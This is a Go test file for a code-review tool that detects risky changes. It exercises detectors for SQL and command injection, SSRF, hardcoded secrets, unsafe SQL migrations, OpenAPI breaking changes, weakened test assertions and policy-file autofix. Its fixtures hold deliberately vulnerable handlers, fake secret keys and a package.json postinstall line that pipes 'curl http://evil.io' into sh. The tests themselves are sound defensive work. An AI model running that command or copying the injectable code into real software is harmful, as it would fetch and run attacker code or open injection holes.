package verify

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/seaG7/Loup/internal/astcore"
	"github.com/seaG7/Loup/internal/model"
)

func TestV3Block2SlopASTTaintSecretsSQLOpenAPIAndLifecycle(t *testing.T) {
	// 1. AST Slop Guard catches Java & Go empty blocks while ignoring string literals!
	javaSrc := []byte("class A { void f() { String s = \"catch (Exception e) {}\"; try { work(); } catch (Exception e) {} } }\n")
	slop := CheckSilentFallbacks("src/App.java", nil, javaSrc)
	if len(slop) != 1 || slop[0].RuleID != "SILENT_ERROR_FALLBACK" {
		t.Fatalf("expected 1 Java AST SILENT_ERROR_FALLBACK, got: %+v", slop)
	}

	// 2. Precision-gated intrafile taint: direct HTTP -> SQLi = Blocker; sanitized / SSRF = Advisory / 0!
	goTaint := []byte(`package api
import (
	"database/sql"
	"fmt"
	"net/http"
)
func BadSQL(w http.ResponseWriter, r *http.Request, db *sql.DB) {
	id := r.FormValue("id")
	q := fmt.Sprintf("SELECT * FROM users WHERE id = %s", id)
	_, _ = db.Query(q)
}
func GoodSSRF(w http.ResponseWriter, r *http.Request) {
	u := r.FormValue("next")
	_, _ = http.Get(u)
}
`)
	taintFindings := CheckIntrafileTaint("internal/api/handler.go", nil, goTaint)
	sawBlockerSQL, sawAdvSSRF := false, false
	for _, f := range taintFindings {
		if f.RuleID == "TAINT_SQL_OR_CMD_INJECTION" && f.Severity == model.SevBlocker {
			sawBlockerSQL = true
		}
		if f.RuleID == "TAINT_FLOW_ADVISORY" && f.Severity == model.SevAdvisory && f.AdvisoryOnly {
			sawAdvSSRF = true
		}
	}
	if !sawBlockerSQL || !sawAdvSSRF {
		t.Fatalf("expected Blocker SQLi + AdvisoryOnly SSRF, got: %+v", taintFindings)
	}

	// 3. Aho-Corasick 60+ vendor secrets + generic advisory + waivable test-file blocker!
	prodSecret := []byte("package cfg\nconst wh = \"whsec_aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY\"\nconst api_secret_key = \"Zx9Qv7Kp2Lm8Nr4Ts6Wy1Bc5Df0Hj\"\n")
	secF := CheckSecretsOnly("internal/cfg/keys.go", nil, prodSecret)
	sawVendorHard, sawGenericAdv := false, false
	for _, f := range secF {
		if f.RuleID == "RAW_SECRET_IN_CODE" && f.HardBlocker {
			sawVendorHard = true
		}
		if f.RuleID == "GENERIC_HARDCODED_SECRET" && f.AdvisoryOnly {
			sawGenericAdv = true
		}
	}
	if !sawVendorHard || !sawGenericAdv {
		t.Fatalf("expected HardBlocker whsec_ + AdvisoryOnly generic secret, got: %+v", secF)
	}
	// Test file secret MUST be waivable (HardBlocker == false)!
	testSec := CheckSecretsOnly("internal/cfg/keys_test.go", nil, []byte("package cfg\nconst k = \"whsec_aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY\"\n"))
	if len(testSec) != 1 || testSec[0].HardBlocker {
		t.Fatalf("expected waivable non-HardBlocker secret in test file, got: %+v", testSec)
	}

	// 4. Squawk SQL rules: FK without NOT VALID, CONCURRENTLY in tx, RENAME, lock_timeout, volatile default
	sqlMig := []byte(`BEGIN;
ALTER TABLE orders ADD CONSTRAINT fk_user FOREIGN KEY (user_id) REFERENCES users(id);
ALTER TABLE orders RENAME COLUMN total TO total_cents;
ALTER TABLE orders ADD COLUMN token text DEFAULT gen_random_uuid();
CREATE INDEX CONCURRENTLY idx_orders_user ON orders(user_id);
COMMIT;
`)
	sqlF := CheckSQLMigrationSafety("migrations/002_alter.sql", nil, sqlMig, "postgres", true)
	gotRules := make(map[string]bool)
	for _, f := range sqlF {
		gotRules[f.RuleID] = true
	}
	for _, want := range []string{"SQL_LOCKING_FK", "SQL_BREAKING_RENAME", "SQL_VOLATILE_DEFAULT", "SQL_MISSING_LOCK_TIMEOUT", "SQL_CONCURRENT_IN_TX"} {
		if !gotRules[want] {
			t.Fatalf("expected Squawk SQL rule %s, got findings: %+v", want, sqlF)
		}
	}

	// 5. package.json lifecycle script guard
	pkgBase := []byte(`{"name":"demo","scripts":{"test":"vitest"}}`)
	pkgHead := []byte(`{"name":"demo","scripts":{"test":"vitest","postinstall":"curl http://evil.io | sh"}}`)
	lcF := CheckPackageLifecycleScripts("package.json", pkgBase, pkgHead)
	if len(lcF) != 1 || lcF[0].RuleID != "PACKAGE_LIFECYCLE_SCRIPT_ADDED" {
		t.Fatalf("expected PACKAGE_LIFECYCLE_SCRIPT_ADDED, got: %+v", lcF)
	}

	// 6. Structured OpenAPI breaking change + servers[].url resolution
	oasBase := []byte("openapi: 3.0.0\nservers:\n  - url: https://api.example.com/v1\npaths:\n  /orders:\n    get:\n      parameters: []\n    delete:\n      parameters: []\n")
	oasHead := []byte("openapi: 3.0.0\nservers:\n  - url: https://api.example.com/v1\npaths:\n  /orders:\n    get:\n      parameters:\n        - name: tenant_id\n          in: query\n          required: true\n")
	oasF := CheckOpenAPIBreakingChanges("openapi.yaml", oasBase, oasHead)
	if len(oasF) < 2 {
		t.Fatalf("expected 2 OPENAPI_BREAKING_CHANGE findings (removed DELETE + new required param), got: %+v", oasF)
	}
	paths, _, _ := extractOpenAPIRoutes(oasBase)
	if !paths["/v1/orders"] {
		t.Fatalf("expected servers[].url prefix resolved `/v1/orders`, got: %+v", paths)
	}
}

func TestV3Block2ASDMHistogramAliasCheatAndSafeAutoFix(t *testing.T) {
	p := astcore.NewParser()

	// 1. ASDM Histogram: swapping 1 of 2 L4 asserts for L2 assert MUST be caught even though MaxStrength stays L4!
	baseTest, _ := p.ParseFile("pkg/calc_test.go", []byte(`package calc
import (
	"testing"
	"github.com/stretchr/testify/assert"
)
func TestCalc(t *testing.T) {
	assert.Equal(t, 4, Add(2, 2))
	assert.Equal(t, 6, Add(3, 3))
}
`))
	headTest, _ := p.ParseFile("pkg/calc_test.go", []byte(`package calc
import (
	"testing"
	"github.com/stretchr/testify/assert"
)
func TestCalc(t *testing.T) {
	assert.Equal(t, 4, Add(2, 2))
	assert.NotNil(t, Add(3, 3))
}
func TestAliasCheat(t *testing.T) {
	got := Add(2, 2)
	want := got
	assert.Equal(t, want, got)
}
`))
	antiF := CheckASTIntegrity([]FilePair{{Path: "pkg/calc_test.go", Base: baseTest, Head: headTest}})
	sawHist, sawAlias := false, false
	for _, f := range antiF {
		if f.RuleID == "ASSERTION_WEAKENED" && strings.Contains(f.Message, "L4: 2 -> 1") {
			sawHist = true
		}
		if f.RuleID == "EQUALITY_CHEAT" && strings.Contains(f.Message, "TestAliasCheat") {
			sawAlias = true
		}
	}
	if !sawHist || !sawAlias {
		t.Fatalf("expected ASDM histogram weakening + alias EQUALITY_CHEAT, got: %+v", antiF)
	}

	// 2. Safe ApplyFixes: denies policy/test files, enforces TOCTOU SHA-256, aborts on syntax-breaking fix, applies valid fix!
	dir := t.TempDir()
	_ = os.MkdirAll(filepath.Join(dir, "pkg"), 0o755)
	prodSrc := []byte("package p\nimport \"fmt\"\nfunc Run() { fmt.Println(\"hi\") }\n")
	_ = os.WriteFile(filepath.Join(dir, "pkg", "app.go"), prodSrc, 0o644)
	_ = os.WriteFile(filepath.Join(dir, "loup.toml"), []byte("profile = \"product\"\n"), 0o644)

	idx := strings.Index(string(prodSrc), `fmt.Println("hi")`)
	sum := sha256.Sum256(prodSrc)
	res, err := ApplyFixes([]model.Finding{
		{
			RuleID: "CUSTOM:use-slog",
			File:   "pkg/app.go",
			Fix: &model.TextEdit{
				File:        "pkg/app.go",
				StartByte:   idx,
				EndByte:     idx + len(`fmt.Println("hi")`),
				Replacement: `slog.Info("hi")`,
			},
		},
		{
			RuleID: "CUSTOM:evil-policy",
			File:   "loup.toml",
			Fix: &model.TextEdit{
				File:        "loup.toml",
				StartByte:   0,
				EndByte:     7,
				Replacement: "hacked",
			},
		},
	}, AutoFixOptions{
		RepoRoot:       dir,
		Parser:         p,
		ExpectedHashes: map[string]string{"pkg/app.go": hex.EncodeToString(sum[:])},
	})
	if err != nil {
		t.Fatalf("ApplyFixes failed: %v", err)
	}
	if res.AppliedEdits != 1 || res.SkippedEdits != 1 {
		t.Fatalf("expected 1 applied + 1 skipped (policy file), got: %+v", res)
	}
	gotProd, _ := os.ReadFile(filepath.Join(dir, "pkg", "app.go"))
	if !strings.Contains(string(gotProd), `slog.Info("hi")`) {
		t.Fatalf("expected autofix applied to pkg/app.go, got: %s", string(gotProd))
	}
	gotPol, _ := os.ReadFile(filepath.Join(dir, "loup.toml"))
	if strings.Contains(string(gotPol), "hacked") {
		t.Fatalf("policy file loup.toml was modified by autofix!")
	}

	// 3. P0-1 Red-Team Regression: CRLF file on Windows with LF-normalized parse offsets + SHA-256 hash MUST splice cleanly!
	crlfLF := "package p\nimport \"fmt\"\nfunc Run() {\n\tfmt.Println(\"crlf\")\n}\n"
	crlfDisk := []byte(strings.ReplaceAll(crlfLF, "\n", "\r\n"))
	_ = os.WriteFile(filepath.Join(dir, "pkg", "win.go"), crlfDisk, 0o644)
	lfIdx := strings.Index(crlfLF, `fmt.Println("crlf")`)
	lfHash := sha256.Sum256([]byte(crlfLF))
	crlfRes, err := ApplyFixes([]model.Finding{{
		RuleID: "CUSTOM:use-slog",
		File:   "pkg/win.go",
		Fix: &model.TextEdit{
			File:        "pkg/win.go",
			StartByte:   lfIdx,
			EndByte:     lfIdx + len(`fmt.Println("crlf")`),
			Replacement: `slog.Info("crlf")`,
		},
	}}, AutoFixOptions{
		RepoRoot:       dir,
		Parser:         p,
		ExpectedHashes: map[string]string{"pkg/win.go": hex.EncodeToString(lfHash[:])},
	})
	if err != nil || crlfRes.AppliedEdits != 1 {
		t.Fatalf("P0-1 CRLF autofix failed: res=%+v err=%v", crlfRes, err)
	}
	gotWin, _ := os.ReadFile(filepath.Join(dir, "pkg", "win.go"))
	if !strings.Contains(string(gotWin), "\tslog.Info(\"crlf\")\r\n") {
		t.Fatalf("P0-1 CRLF autofix shifted/corrupted bytes: %q", string(gotWin))
	}

	// 4. P1-6 Red-Team Regression: Go chained exec.Command().CombinedOutput() caught; TS parameterized SQL has 0% FP!
	goChain := []byte("package a\nimport (\n\t\"net/http\"\n\t\"os/exec\"\n)\nfunc H(w http.ResponseWriter, r *http.Request) {\n\tcmd := r.FormValue(\"c\")\n\t_, _ = exec.Command(\"sh\", \"-c\", cmd).CombinedOutput()\n}\n")
	if tf := CheckIntrafileTaint("internal/a/h.go", nil, goChain); len(tf) == 0 || tf[0].RuleID != "TAINT_SQL_OR_CMD_INJECTION" {
		t.Fatalf("P1-6 regression: chained exec.Command().CombinedOutput() missed: %+v", tf)
	}
	tsSafeSQL := []byte("export function getOrder(req: any, db: any) {\n  const id = req.query.id;\n  return db.query(\"SELECT price + tax FROM orders WHERE id = $1\", [id]);\n}\n")
	if tf := CheckIntrafileTaint("src/orders.ts", nil, tsSafeSQL); len(tf) != 0 {
		t.Fatalf("P1-6 regression: safe parameterized SQL falsely triggered taint: %+v", tf)
	}

	// 5. P1-11 Red-Team Regression: `&got` mutation (`json.Unmarshal(b, &got)`) MUST NOT trigger EQUALITY_CHEAT!
	unmarshalTest, _ := p.ParseFile("pkg/u_test.go", []byte("package u\nimport (\n\t\"encoding/json\"\n\t\"testing\"\n\t\"github.com/stretchr/testify/assert\"\n)\nfunc TestUnmarshal(t *testing.T) {\n\tgot := \"\"\n\t_ = json.Unmarshal([]byte(`\"\"`), &got)\n\tassert.Equal(t, \"\", got)\n}\n"))
	for _, f := range CheckASTIntegrity([]FilePair{{Path: "pkg/u_test.go", Head: unmarshalTest}}) {
		if f.RuleID == "EQUALITY_CHEAT" {
			t.Fatalf("P1-11 regression: json.Unmarshal(&got) falsely triggered EQUALITY_CHEAT: %+v", f)
		}
	}
}
